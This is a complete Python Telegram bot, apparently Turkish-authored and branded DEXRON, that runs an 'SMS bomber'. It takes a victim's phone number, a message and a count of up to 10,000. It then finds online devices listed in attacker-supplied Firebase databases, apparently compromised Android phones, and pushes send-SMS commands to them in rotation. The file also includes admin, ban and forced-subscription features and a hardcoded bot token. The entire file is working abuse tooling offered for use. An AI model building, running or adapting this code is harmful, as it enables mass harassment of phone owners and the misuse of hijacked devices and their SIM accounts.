import subprocess, sys

paketler = ["aiogram", "aiohttp", "cfonts", "colorama"]
for p in paketler:
    try:
        __import__(p.replace("-", "_"))
    except ImportError:
        subprocess.run([sys.executable, "-m", "pip", "install", "-q", p], capture_output=True)

import asyncio, json, os, re, time, logging, random
from datetime import datetime
from typing import Dict, List, Optional
import aiohttp
from aiogram import Bot, Dispatcher, F, Router, types
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from cfonts import render
from colorama import Fore, Style, init

init(autoreset=True)

WHITE  = Fore.LIGHTWHITE_EX + Style.BRIGHT
CYAN   = Fore.LIGHTCYAN_EX + Style.BRIGHT
RED    = Fore.LIGHTRED_EX + Style.BRIGHT
GREEN  = Fore.LIGHTGREEN_EX + Style.BRIGHT
YELLOW = Fore.LIGHTYELLOW_EX + Style.BRIGHT
RESET  = Style.RESET_ALL

DEV   = "@Dexronpy"
KANAL = "@Dexronpy"

def temizle():
    os.system("cls" if os.name == "nt" else "clear")

def baslik():
    temizle()
    print(render("DEXRON", colors=["white", "blue"], align="center"))
    print(WHITE + f"⚜️ Dev : {DEV}  |  ⚜️ Kanal : {KANAL}" + RESET)
    print()

baslik()

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(name)s — %(message)s")
log = logging.getLogger("DEXRON")

BOT_TOKEN = "9109624287:AAFjkS6hNE3AEgu4-kzwSLfOBuma1LWUvKA"
OWNER_ID = 7803812690
DATA_FILE = "dexron_sms_data.json"
VERSION = "v1.0"
MAX_CONCURRENT = 500
MAX_COUNT = 10000

SC_MAP = {
    'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ꜰ', 'g': 'ɢ',
    'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ',
    'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ',
    'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ'
}

def sc(text):
    if not isinstance(text, str):
        return str(text)
    parts = re.split(r'(<[^>]+>)', text)
    for i in range(0, len(parts), 2):
        parts[i] = "".join(SC_MAP.get(c.lower(), c) for c in parts[i])
    return "".join(parts)

def styled_box(title, body):
    return (
        f"╭─── ✧ ─────────────── ✧ ───╮\n"
        f"┃ ✨ {sc(title).upper()}\n"
        f"┣─── ✧ ─────────────── ✧ ───┤\n"
        f"{body}\n"
        f"╰─── ✧ ─────────────── ✧ ───╯"
    )

async def animate_edit(msg, text, duration=2):
    frames = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
    for i in range(duration * 5):
        try:
            await msg.edit_text(f"<code>{frames[i % 10]}</code> {text}", parse_mode="HTML")
        except:
            pass
        await asyncio.sleep(0.2)

async def check_fj(bot, user_id, channels):
    if not channels:
        return True
    for ch in channels:
        try:
            m = await bot.get_chat_member(ch, user_id)
            if m.status in ["left", "kicked", None]:
                return False
        except:
            return False
    return True

async def send_fj_ui(event, channels):
    text = sc("✨ ZORUNLU ABONELIK ✨\n\n")
    text += sc("Devam etmek icin kanallara katil:\n\n")
    kb = []
    for i, ch in enumerate(channels):
        text += f"🔗 <code>{ch}</code>\n"
        url = f"https://t.me/{ch.replace('@', '')}"
        kb.append([types.InlineKeyboardButton(text=sc(f"📢 KANAL {i+1}"), url=url)])
    kb.append([types.InlineKeyboardButton(text=sc("🔄 DOGRULA"), callback_data="fj_verify")])
    markup = types.InlineKeyboardMarkup(inline_keyboard=kb)
    if isinstance(event, types.Message):
        await event.answer(text, reply_markup=markup, parse_mode="HTML")
    else:
        await event.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

class Form(StatesGroup):
    fb_add_url = State()
    fb_add_api = State()
    bomb_number = State()
    bomb_message = State()
    bomb_count = State()
    fj_add_channel = State()

def default_data():
    return {
        "admins": [OWNER_ID],
        "firebases": [],
        "banned": [],
        "force_join": [],
        "stats": {"total_sent": 0, "total_failed": 0, "total_bombings": 0}
    }

def load():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r") as f:
            d = json.load(f)
        for k, v in default_data().items():
            if k not in d:
                d[k] = v
        return d
    return default_data()

def save(d):
    with open(DATA_FILE, "w") as f:
        json.dump(d, f, indent=2)

def is_admin(uid, d):
    return uid in d.get("admins", []) or uid == OWNER_ID

def is_banned(uid, d):
    return uid in d.get("banned", [])

def kb(rows):
    keyboard = []
    for row in rows:
        btn_row = []
        for item in row:
            if isinstance(item, tuple) and len(item) >= 2:
                btn_row.append(types.InlineKeyboardButton(text=item[0], callback_data=item[1]))
        if btn_row:
            keyboard.append(btn_row)
    return types.InlineKeyboardMarkup(inline_keyboard=keyboard)

async def fb_get(base, path, api_key=""):
    url = base.rstrip("/") + path
    if api_key:
        url += f"?auth={api_key}"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, timeout=15) as r:
                if r.status == 200:
                    txt = await r.text()
                    return {} if txt == "null" or txt == "" else json.loads(txt)
    except:
        pass
    return {}

async def fb_put(base, path, payload, api_key=""):
    url = base.rstrip("/") + path
    if api_key:
        url += f"?auth={api_key}"
    for attempt in range(3):
        try:
            async with aiohttp.ClientSession() as s:
                async with s.put(url, json=payload, timeout=15) as r:
                    if 200 <= r.status < 300:
                        return True
        except:
            pass
        await asyncio.sleep(0.5 * (attempt + 1))
    return False

def is_device_online(device_data):
    for flag in ["isOnline", "online", "connected", "status"]:
        if flag in device_data and device_data[flag] in (True, 1, "online", "active", "true"):
            return True
    return False

async def discover_online_devices(fb):
    data = await fb_get(fb["url"], "/clients.json", fb.get("api_key", ""))
    if not data or not isinstance(data, dict):
        return []
    devices = []
    for device_id, device_data in data.items():
        if not is_device_online(device_data):
            continue
        sims = device_data.get("sims", [])
        if not sims:
            sims = [{"simSlotIndex": 0, "phoneNumber": device_data.get("phoneNumber", "")}]
        for sim in sims:
            devices.append({
                "fb_id": fb["id"],
                "fb_url": fb["url"],
                "api_key": fb.get("api_key", ""),
                "device_id": device_id,
                "device_name": device_data.get("deviceName", device_id),
                "sim_slot": sim.get("simSlotIndex", 0),
                "phone_number": sim.get("phoneNumber", ""),
                "battery": device_data.get("battery", 0)
            })
    return devices

async def discover_all_devices(firebases):
    tasks = [discover_online_devices(fb) for fb in firebases]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    all_devices = []
    for res in results:
        if isinstance(res, list):
            all_devices.extend(res)
    return all_devices

async def send_single_sms(device, to, message):
    payload = {
        "from": device["sim_slot"],
        "to": to.strip(),
        "message": message.strip(),
        "isSended": False,
        "timestamp": int(time.time()),
        "deviceId": device["device_id"],
        "simSlot": device["sim_slot"]
    }
    path = f"/clients/{device['device_id']}/webhookEvent/sendSms.json"
    success = await fb_put(device["fb_url"], path, payload, device.get("api_key", ""))
    return success, device["device_name"], device["device_id"]

_bombing_tasks = {}
_bombing_status = {}

async def bomber_worker(bot, user_id, number, message, count):
    d = load()
    firebases = d.get("firebases", [])
    if not firebases:
        await bot.send_message(user_id, sc("❌ FIREBASE YOK, ADMINE YAZ."))
        return

    status_msg = await bot.send_message(user_id, sc("🔍 ONLINE CIHAZLAR ARANIYOR..."), parse_mode="HTML")
    await animate_edit(status_msg, sc("TARANIYOR..."), 2)

    all_devices = await discover_all_devices(firebases)
    if not all_devices:
        await status_msg.edit_text(sc("❌ ONLINE CIHAZ YOK."), parse_mode="HTML")
        return

    await status_msg.edit_text(
        styled_box("HAZIRLIK",
        f"📱 {sc('ONLINE CIHAZ')}: <b>{len(all_devices)}</b>\n"
        f"🎯 {sc('HEDEF SAYI')}: <b>{count}</b>\n"
        f"📞 {sc('HEDEF')}: <code>{number}</code>\n\n"
        f"<i>{sc('BASLIYOR...')}</i>"), parse_mode="HTML")

    sent, failed, start_time = 0, 0, time.time()
    _bombing_status[user_id] = {"total": count, "sent": 0, "failed": 0, "devices": len(all_devices), "start": start_time, "running": True, "number": number}

    total_devices = len(all_devices)
    device_index = 0

    for i in range(count):
        device = all_devices[device_index % total_devices]
        device_index += 1
        success, _, _ = await send_single_sms(device, number, message)
        if success:
            sent += 1
        else:
            failed += 1

        _bombing_status[user_id]["sent"] = sent
        _bombing_status[user_id]["failed"] = failed

        progress = int((sent + failed) / count * 100)
        if progress % 10 == 0 or sent + failed >= count:
            try:
                bar_len = 15
                filled = int(bar_len * (sent + failed) / count)
                bar = "▰" * filled + "▱" * (bar_len - filled)
                await status_msg.edit_text(
                    styled_box("DEVAM EDIYOR",
                    f"📞 <code>{number}</code>\n"
                    f"✅ {sc('GONDERILEN')}: <b>{sent}</b> | ❌ {sc('BASARISIZ')}: <b>{failed}</b>\n"
                    f"📊 <code>{bar}</code> {progress}%\n"
                    f"⏱ {sc('SURE')}: {int(time.time() - start_time)}s\n\n"
                    f"<i>{sc('/stop ILE DURDUR')}</i>"), parse_mode="HTML")
            except:
                pass

        if user_id in _bombing_tasks and _bombing_tasks[user_id].cancelled():
            break
        await asyncio.sleep(0.05)

    _bombing_status[user_id]["running"] = False
    d = load()
    d["stats"]["total_sent"] += sent
    d["stats"]["total_failed"] += failed
    d["stats"]["total_bombings"] += 1
    save(d)

    final_msg = styled_box("TAMAMLANDI",
        f"📞 <code>{number}</code>\n"
        f"✅ {sc('GONDERILEN')}: <b>{sent}</b>\n"
        f"❌ {sc('BASARISIZ')}: <b>{failed}</b>\n"
        f"⏱ {sc('SURE')}: {int(time.time() - start_time)}s\n"
        f"📈 {sc('BASARI ORANI')}: <b>{round(sent/(sent+failed)*100, 1) if sent+failed>0 else 0}%</b>")
    try:
        await bot.send_message(user_id, final_msg, parse_mode="HTML")
    except:
        await bot.send_message(user_id, f"✅ {sent} | ❌ {failed}")
    if user_id in _bombing_tasks:
        del _bombing_tasks[user_id]

async def start_bombing(bot, user_id, number, message, count):
    if user_id in _bombing_tasks:
        _bombing_tasks[user_id].cancel()
        await asyncio.sleep(0.5)
    task = asyncio.create_task(bomber_worker(bot, user_id, number, message, count))
    _bombing_tasks[user_id] = task
    return task

def stop_bombing(user_id):
    if user_id in _bombing_tasks:
        _bombing_tasks[user_id].cancel()
        del _bombing_tasks[user_id]
        return True
    return False

def main_menu(uid, d):
    rows = []
    if is_admin(uid, d):
        rows.append([(sc("🛡 ADMIN PANEL"), "admin:panel")])
    rows.append([(sc("💣 SMS BOMBER BASLAT"), "bomb:start")])
    rows.append([(sc("📊 ISTATISTIK"), "stats:show"), (sc("📡 CANLI DURUM"), "status:show")])
    rows.append([(sc("❓ YARDIM"), "help:show")])
    return kb(rows)

def admin_panel_kb(d):
    fj_count = len(d.get("force_join", []))
    return kb([
        [(sc("🔥 FIREBASE EKLE"), "admin:fb_add"), (sc("📋 LISTELE"), "admin:fb_list")],
        [(sc(f"🔗 ZORUNLU ABONELIK ({fj_count}/2)"), "admin:fj")],
        [(sc("📡 CANLI DURUM"), "admin:status"), (sc("📊 GLOBAL Istatistik"), "admin:stats")],
        [(sc("👥 ADMINLER"), "admin:admins")],
        [(sc("🚫 BANLA"), "admin:ban"), (sc("✅ UNBAN"), "admin:unban")],
        [(sc("🔙 GERI"), "home")]
    ])

def back_button(callback="home"):
    return kb([[("◀️ " + sc("GERI"), callback)]])

R = Router()

@R.message(Command("start"))
async def cmd_start(msg, state):
    await state.clear()
    uid = msg.from_user.id
    d = load()
    channels = d.get("force_join", [])
    if not await check_fj(msg.bot, uid, channels):
        await send_fj_ui(msg, channels)
        return
    if is_banned(uid, d):
        await msg.answer(sc("🚫 BANLANDIN."))
        return
    fb_count = len(d.get("firebases", []))
    text = styled_box("SMS BOMBER",
        f"💣 {sc('MULTI-CIHAZ SMS BOMBER')}\n"
        f"📱 {sc('ONLINE CIHAZLARI OTOMATIK BULUR')}\n"
        f"🚀 {sc('PARALEL GONDERIM')}\n\n"
        f"📡 {sc('FIREBASE')}: <b>{fb_count}</b>\n\n"
        f"<i>{sc('/stop ILE DURDUR')}</i>")
    await msg.answer(text, reply_markup=main_menu(uid, d), parse_mode="HTML")

@R.message(Command("stop"))
async def cmd_stop(msg):
    if stop_bombing(msg.from_user.id):
        await msg.answer(sc("⏹ DURDURULDU."), parse_mode="HTML")
    else:
        await msg.answer(sc("ℹ️ AKTIF BOMBER YOK."))

@R.callback_query(F.data == "fj_verify")
async def cb_fj_verify(cq):
    d = load()
    channels = d.get("force_join", [])
    if await check_fj(cq.bot, cq.from_user.id, channels):
        await cq.answer(sc("✅ DOGRULANDI."), show_alert=True)
        await cb_home(cq)
    else:
        await cq.answer(sc("❌ HALA KATILMADIN."), show_alert=True)

@R.callback_query(F.data == "help:show")
async def cb_help(cq):
    await cq.answer()
    text = styled_box("YARDIM",
        f"1️⃣ {sc('SMS BOMBER BASLAT')}\n"
        f"2️⃣ {sc('TELEFON NUMARASI GIR')}\n"
        f"3️⃣ {sc('MESAJ GIR')}\n"
        f"4️⃣ {sc('ADET GIR')}\n\n"
        f"⚡ {sc('OZELLIKLER')}\n"
        f"• {sc('OTOMATIK CIHAZ BULMA')}\n"
        f"• {sc('PARALEL GONDERIM')}\n"
        f"• {sc('CANLI ILERLEME')}")
    await cq.message.edit_text(text, reply_markup=back_button(), parse_mode="HTML")

@R.callback_query(F.data == "home")
async def cb_home(cq, state=None):
    if state:
        await state.clear()
    uid = cq.from_user.id
    d = load()
    channels = d.get("force_join", [])
    if not await check_fj(cq.bot, uid, channels):
        await send_fj_ui(cq, channels)
        return
    fb_count = len(d.get("firebases", []))
    text = styled_box("SMS BOMBER",
        f"💣 {sc('MULTI-CIHAZ SMS BOMBER')}\n"
        f"📡 {sc('FIREBASE')}: <b>{fb_count}</b>\n\n"
        f"<i>{sc('/stop ILE DURDUR')}</i>")
    await cq.message.edit_text(text, reply_markup=main_menu(uid, d), parse_mode="HTML")

@R.callback_query(F.data == "status:show")
async def cb_status(cq):
    d = load()
    firebases = d.get("firebases", [])
    if not firebases:
        await cq.answer(sc("❌ FIREBASE YOK."), show_alert=True)
        return
    await cq.answer(sc("🔍 TARANIYOR..."))
    await animate_edit(cq.message, sc("SENKRONIZE EDILIYOR..."), 2)
    all_devices = await discover_all_devices(firebases)
    text = styled_box("CANLI DURUM", f"📱 {sc('TOPLAM CIHAZ')}: <b>{len(all_devices)}</b>\n\n")
    for i, fb in enumerate(firebases):
        fb_devices = [d for d in all_devices if d["fb_id"] == fb["id"]]
        text += f"🔥 {sc('NODE')} #{i+1}: 🟢 <b>{len(fb_devices)}</b> {sc('ONLINE')}\n"
    text += f"\n🕐 {sc('SON SENKRON')}: {datetime.now().strftime('%H:%M:%S')}"
    await cq.message.edit_text(text, reply_markup=back_button(), parse_mode="HTML")

@R.callback_query(F.data == "stats:show")
async def cb_stats(cq):
    uid = cq.from_user.id
    status = _bombing_status.get(uid, {})
    if status and status.get("running"):
        elapsed = int(time.time() - status.get("start", time.time()))
        text = styled_box("AKTIF DURUM",
            f"📞 <code>{status.get('number', '?')}</code>\n"
            f"✅ {sc('GONDERILEN')}: <b>{status.get('sent', 0)}</b>\n"
            f"❌ {sc('BASARISIZ')}: <b>{status.get('failed', 0)}</b>\n"
            f"📱 {sc('CIHAZLAR')}: <b>{status.get('devices', 0)}</b>\n"
            f"⏱ {sc('SURE')}: {elapsed}s")
    else:
        d = load()
        gs = d.get("stats", {"total_sent": 0, "total_failed": 0, "total_bombings": 0})
        text = styled_box("GLOBAL ISTATISTIK",
            f"🔥 {sc('NODE')}: <b>{len(d.get('firebases', []))}</b>\n"
            f"✅ {sc('TOPLAM GONDERILEN')}: <b>{gs.get('total_sent', 0)}</b>\n"
            f"❌ {sc('TOPLAM BASARISIZ')}: <b>{gs.get('total_failed', 0)}</b>\n"
            f"💣 {sc('CALISMA')}: <b>{gs.get('total_bombings', 0)}</b>")
    await cq.message.edit_text(text, reply_markup=back_button(), parse_mode="HTML")

@R.callback_query(F.data == "bomb:start")
async def cb_bomb_start(cq, state):
    uid = cq.from_user.id
    d = load()
    channels = d.get("force_join", [])
    if not await check_fj(cq.bot, uid, channels):
        await send_fj_ui(cq, channels)
        return
    if not d.get("firebases"):
        await cq.answer(sc("❌ FIREBASE YOK."), show_alert=True)
        return
    await state.set_state(Form.bomb_number)
    await cq.message.edit_text(
        styled_box("HEDEF",
        f"📞 {sc('TELEFON NUMARASI GIR')}\n\n"
        f"{sc('FORMAT')}: <code>+905012345678</code>\n\n"
        f"<i>{sc('/cancel ILE IPTAL')}</i>"),
        reply_markup=kb([[("❌ " + sc("IPTAL"), "home")]]), parse_mode="HTML")

@R.message(Form.bomb_number)
async def process_number(msg, state):
    number = msg.text.strip()
    if not re.match(r'^\+?[0-9]{8,15}$', number):
        await msg.answer(sc("❌ GECERSIZ NUMARA."))
        return
    await state.update_data(number=number)
    await state.set_state(Form.bomb_message)
    await msg.answer(sc("💬 MESAJ GIR\n\n<i>/cancel ILE IPTAL</i>"), parse_mode="HTML",
                     reply_markup=kb([[("❌ " + sc("IPTAL"), "home")]]))

@R.message(Form.bomb_message)
async def process_message(msg, state):
    message = msg.text.strip()
    if not message:
        await msg.answer(sc("❌ MESAJ BOS."))
        return
    await state.update_data(message=message)
    await state.set_state(Form.bomb_count)
    await msg.answer(f"{sc('🔁 ADET GIR')}\n\n{sc('MAKS')}: {MAX_COUNT}\n\n<i>{sc('/cancel ILE IPTAL')}</i>",
                     parse_mode="HTML", reply_markup=kb([[("❌ " + sc("IPTAL"), "home")]]))

@R.message(Form.bomb_count)
async def process_count(msg, state):
    try:
        count = int(msg.text.strip())
        if count < 1 or count > MAX_COUNT:
            await msg.answer(sc(f"❌ 1-{MAX_COUNT} ARASI OLMALI."))
            return
    except:
        await msg.answer(sc("❌ GECERLI SAYI GIR."))
        return
    data = await state.get_data()
    number, message = data.get("number"), data.get("message")
    await state.clear()
    await msg.answer(
        styled_box("ONAYLA",
        f"📞 {sc('HEDEF')}: <code>{number}</code>\n"
        f"💬 {sc('MESAJ')}: <code>{message[:30]}{'...' if len(message)>30 else ''}</code>\n"
        f"🔁 {sc('ADET')}: <b>{count}</b>\n\n"
        f"<b>{sc('EMIN MISIN?')}</b>"),
        parse_mode="HTML",
        reply_markup=kb([
            [("✅ " + sc("BASLAT"), f"bomb:confirm:{number}:{count}")],
            [("❌ " + sc("IPTAL"), "home")]
        ])
    )
    await state.update_data(bomb_message=message)

@R.callback_query(F.data.startswith("bomb:confirm:"))
async def cb_bomb_confirm(cq, state):
    parts = cq.data.split(":")
    number, count = parts[2], int(parts[3])
    data = await state.get_data()
    message = data.get("bomb_message", "Hello!")
    await state.clear()
    await cq.answer(sc("💣 BASLIYOR..."))
    await cq.message.edit_text(sc("⏳ HAZIRLANIYOR..."), parse_mode="HTML")
    await start_bombing(cq.bot, cq.from_user.id, number, message, count)

@R.callback_query(F.data == "admin:panel")
async def cb_admin_panel(cq):
    uid = cq.from_user.id
    d = load()
    if not is_admin(uid, d):
        await cq.answer(sc("🚫 ADMIN DEGILSIN."), show_alert=True)
        return
    fb_count = len(d.get("firebases", []))
    text = styled_box("ADMIN PANEL",
        f"🔥 {sc('NODE')}: <b>{fb_count}</b>\n"
        f"📊 {sc('TOPLAM GONDERILEN')}: <b>{d.get('stats', {}).get('total_sent', 0)}</b>\n"
        f"👥 {sc('ADMIN')}: <b>{len(d.get('admins', []))}</b>\n"
        f"🚫 {sc('BANLI')}: <b>{len(d.get('banned', []))}</b>")
    await cq.message.edit_text(text, reply_markup=admin_panel_kb(d), parse_mode="HTML")

@R.callback_query(F.data == "admin:fj")
async def cb_admin_fj(cq):
    d = load()
    channels = d.get("force_join", [])
    text = styled_box("ZORUNLU ABONELIK", f"{sc('KANALLAR')}: <b>{len(channels)}/2</b>\n\n")
    kb_rows = []
    for ch in channels:
        text += f"🔗 <code>{ch}</code>\n"
        kb_rows.append([(sc(f"🗑 SIL {ch}"), f"admin:fj_del:{ch}")])
    if len(channels) < 2:
        kb_rows.append([(sc("➕ KANAL EKLE"), "admin:fj_add")])
    kb_rows.append([("◀️ " + sc("GERI"), "admin:panel")])
    await cq.message.edit_text(text, reply_markup=kb(kb_rows), parse_mode="HTML")

@R.callback_query(F.data == "admin:fj_add")
async def cb_admin_fj_add(cq, state):
    await state.set_state(Form.fj_add_channel)
    await cq.message.edit_text(
        styled_box("KANAL EKLE", f"{sc('KANAL USERNAME GIR')}\n\n{sc('ORNEK')}: <code>@kanal</code>\n\n<i>{sc('BOT KANALDA ADMIN OLMALI!')}</i>"),
        reply_markup=kb([[("❌ " + sc("IPTAL"), "admin:fj")]]), parse_mode="HTML")

@R.message(Form.fj_add_channel)
async def process_fj_add(msg, state):
    ch = msg.text.strip()
    if not ch.startswith("@"):
        await msg.answer(sc("❌ @ ILE BASLAMALI."))
        return
    d = load()
    if len(d.get("force_join", [])) >= 2:
        await msg.answer(sc("❌ MAKS 2 KANAL."))
        await state.clear()
        return
    d["force_join"].append(ch)
    save(d)
    await state.clear()
    await msg.answer(sc(f"✅ {ch} EKLENDI."), reply_markup=admin_panel_kb(d), parse_mode="HTML")

@R.callback_query(F.data.startswith("admin:fj_del:"))
async def cb_admin_fj_del(cq):
    ch = cq.data.split(":", 2)[2]
    d = load()
    if ch in d["force_join"]:
        d["force_join"].remove(ch)
        save(d)
    await cb_admin_fj(cq)

@R.callback_query(F.data == "admin:fb_add")
async def cb_fb_add(cq, state):
    uid = cq.from_user.id
    d = load()
    if not is_admin(uid, d):
        await cq.answer(sc("🚫 ADMIN DEGILSIN."), show_alert=True)
        return
    await state.set_state(Form.fb_add_url)
    await cq.message.edit_text(
        styled_box("FIREBASE EKLE", f"{sc('FIREBASE URL GIR')}\n\n<code>https://your-project.firebaseio.com</code>\n\n<i>{sc('/cancel ILE IPTAL')}</i>"),
        reply_markup=kb([[("❌ " + sc("IPTAL"), "admin:panel")]]), parse_mode="HTML")

@R.message(Form.fb_add_url)
async def process_fb_url(msg, state):
    url = msg.text.strip()
    if not url.startswith("https://"):
        await msg.answer(sc("❌ https:// ILE BASLAMALI."))
        return
    await state.update_data(fb_url=url.rstrip("/"))
    await state.set_state(Form.fb_add_api)
    await msg.answer(sc("🔑 API KEY GIR\n\n<i>'skip' YAZARSAN ATLAR</i>"), parse_mode="HTML",
                     reply_markup=kb([[("❌ " + sc("IPTAL"), "admin:panel")]]))

@R.message(Form.fb_add_api)
async def process_fb_api(msg, state):
    api_key = msg.text.strip()
    if api_key.lower() == "skip":
        api_key = ""
    data = await state.get_data()
    d = load()
    d["firebases"].append({"id": str(int(time.time())), "url": data.get("fb_url"), "api_key": api_key})
    save(d)
    await state.clear()
    await msg.answer(sc("✅ FIREBASE EKLENDI."), reply_markup=admin_panel_kb(d), parse_mode="HTML")

@R.callback_query(F.data == "admin:fb_list")
async def cb_fb_list(cq):
    d = load()
    fbs = d.get("firebases", [])
    if not fbs:
        await cq.answer(sc("❌ FIREBASE YOK."), show_alert=True)
        return
    text = styled_box("FIREBASE LISTESI", "\n".join([f"🔥 {sc('NODE')} #{i+1} 🔑 {'✅' if fb.get('api_key') else '❌'}" for i, fb in enumerate(fbs)]))
    rows = [[(f"🗑 SIL #{i+1}", f"admin:fb_del:{fb['id']}") for i, fb in enumerate(fbs)]]
    rows.append([("◀️ " + sc("GERI"), "admin:panel")])
    await cq.message.edit_text(text, reply_markup=kb(rows), parse_mode="HTML")

@R.callback_query(F.data.startswith("admin:fb_del:"))
async def cb_fb_del(cq):
    fb_id = cq.data.split(":")[2]
    d = load()
    d["firebases"] = [fb for fb in d.get("firebases", []) if fb["id"] != fb_id]
    save(d)
    await cq.answer(sc("🗑 SILINDI."), show_alert=True)
    await cb_fb_list(cq)

@R.callback_query(F.data == "admin:admins")
async def cb_admins(cq):
    d = load()
    admins = d.get("admins", [OWNER_ID])
    text = styled_box("ADMIN YONETIMI", "\n".join([f"👑 <code>{aid}</code> (Owner)" if aid == OWNER_ID else f"👤 <code>{aid}</code>" for aid in admins]))
    rows = [[(f"🗑 SIL {aid}", f"admin:admin_del:{aid}") for aid in admins if aid != OWNER_ID]]
    rows.append([("◀️ " + sc("GERI"), "admin:panel")])
    await cq.message.edit_text(text, reply_markup=kb(rows), parse_mode="HTML")

@R.callback_query(F.data.startswith("admin:admin_del:"))
async def cb_admin_del(cq):
    admin_id = int(cq.data.split(":")[2])
    if admin_id == OWNER_ID:
        await cq.answer(sc("❌ OWNER SILINEMEZ."), show_alert=True)
        return
    d = load()
    if admin_id in d.get("admins", []):
        d["admins"].remove(admin_id)
        save(d)
    await cq.answer(sc("🗑 SILINDI."), show_alert=True)
    await cb_admins(cq)

@R.callback_query(F.data == "admin:ban")
async def cb_ban(cq, state):
    await state.set_state(Form.bomb_number)
    await cq.message.edit_text(sc("🚫 BAN\n\nUSER ID GIR:\n\n<i>/cancel ILE IPTAL</i>"), parse_mode="HTML",
                               reply_markup=kb([[("❌ " + sc("IPTAL"), "admin:panel")]]))

@R.message(Form.bomb_number)
async def process_ban(msg, state):
    try:
        uid = int(msg.text.strip())
        d = load()
        if uid not in d.get("banned", []):
            d["banned"].append(uid)
            save(d)
        await state.clear()
        await msg.answer(sc(f"🚫 {uid} BANLANDI."), parse_mode="HTML", reply_markup=admin_panel_kb(d))
    except:
        await msg.answer(sc("❌ GECERSIZ ID."))

@R.callback_query(F.data == "admin:unban")
async def cb_unban(cq):
    d = load()
    banned = d.get("banned", [])
    if not banned:
        await cq.answer(sc("✅ BANLI YOK."), show_alert=True)
        return
    rows = [[(f"🔓 {uid}", f"admin:unban_do:{uid}") for uid in banned]]
    rows.append([("◀️ " + sc("GERI"), "admin:panel")])
    await cq.message.edit_text(sc("✅ UNBAN\n\nSEC:"), reply_markup=kb(rows), parse_mode="HTML")

@R.callback_query(F.data.startswith("admin:unban_do:"))
async def cb_unban_do(cq):
    uid = int(cq.data.split(":")[2])
    d = load()
    if uid in d.get("banned", []):
        d["banned"].remove(uid)
        save(d)
    await cq.answer(sc("✅ UNBAN EDILDI."), show_alert=True)
    await cb_unban(cq)

@R.callback_query(F.data == "admin:stats")
async def cb_admin_stats(cq):
    d = load()
    stats = d.get("stats", {"total_sent": 0, "total_failed": 0, "total_bombings": 0})
    total = stats.get("total_sent", 0) + stats.get("total_failed", 0)
    rate = round(stats.get("total_sent", 0) / total * 100, 1) if total > 0 else 0
    text = styled_box("GLOBAL ISTATISTIK",
        f"🔥 {sc('NODE')}: <b>{len(d.get('firebases', []))}</b>\n"
        f"👥 {sc('ADMIN')}: <b>{len(d.get('admins', []))}</b>\n"
        f"🚫 {sc('BANLI')}: <b>{len(d.get('banned', []))}</b>\n\n"
        f"✅ {sc('GONDERILEN')}: <b>{stats.get('total_sent', 0)}</b>\n"
        f"❌ {sc('BASARISIZ')}: <b>{stats.get('total_failed', 0)}</b>\n"
        f"💣 {sc('CALISMA')}: <b>{stats.get('total_bombings', 0)}</b>\n"
        f"📈 {sc('BASARI')}: <b>{rate}%</b>")
    await cq.message.edit_text(text, reply_markup=back_button("admin:panel"), parse_mode="HTML")

async def main():
    if not BOT_TOKEN or BOT_TOKEN == "TOKEN GIR CANO":
        print(RED + "BOT_TOKEN girilmemis cano." + RESET)
        sys.exit(1)
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"✅ @{me.username} started ({VERSION})")
    try:
        await bot.send_message(OWNER_ID, f"🚀 {sc('SMS BOMBER')} {VERSION} {sc('ONLINE')}\n@{me.username}")
    except:
        pass
    try:
        await dp.start_polling(bot)
    finally:
        pass

if __name__ == "__main__":
    asyncio.run(main())